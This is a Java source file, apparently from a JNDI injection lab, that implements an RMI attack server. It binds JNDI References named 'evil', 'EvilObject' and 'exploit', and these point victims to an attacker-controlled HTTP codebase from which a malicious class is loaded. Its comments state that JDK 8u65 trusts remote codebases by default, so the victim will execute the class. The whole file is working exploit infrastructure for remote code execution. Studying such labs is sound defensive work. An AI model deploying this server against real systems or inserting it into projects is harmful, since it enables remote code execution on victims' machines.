package com.jndilab.attack;

import com.sun.jndi.rmi.registry.ReferenceWrapper;

import javax.naming.Reference;
import java.rmi.RemoteException;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

/**
 * RMI attack server.
 *
 * Creates an RMI registry and binds a JNDI Reference that points
 * the victim to our HTTP server to load the malicious class.
 *
 * JDK 8u65: com.sun.jndi.rmi.object.trustURLCodebase=true by default,
 * so the victim WILL follow the remote codebase and load our class.
 */
public class RmiServer {

    private final int port;
    private final String httpUrl;
    private Registry registry;

    public RmiServer(int port, String httpUrl) {
        this.port = port;
        this.httpUrl = httpUrl;
    }

    public void start() throws Exception {
        registry = LocateRegistry.createRegistry(port);
        System.out.println("[RMI] Registry started on port " + port);

        // Create a JNDI Reference that says:
        // - Factory class: EvilObject
        // - Factory location: our HTTP server
        Reference ref = new Reference(
                "EvilObject",           // className
                "EvilObject",           // factory
                httpUrl                 // codebase
        );

        ReferenceWrapper wrapper = new ReferenceWrapper(ref);

        // Bind under multiple names for different attack scenarios
        registry.bind("evil", wrapper);
        registry.bind("EvilObject", wrapper);
        registry.bind("exploit", wrapper);

        System.out.println("[RMI] Bound references:");
        System.out.println("[RMI]   rmi://localhost:" + port + "/evil");
        System.out.println("[RMI]   rmi://localhost:" + port + "/EvilObject");
        System.out.println("[RMI]   rmi://localhost:" + port + "/exploit");
    }

    public void stop() throws RemoteException {
        if (registry != null) {
            for (String name : registry.list()) {
                try { registry.unbind(name); } catch (Exception ignored) {}
            }
        }
    }
}
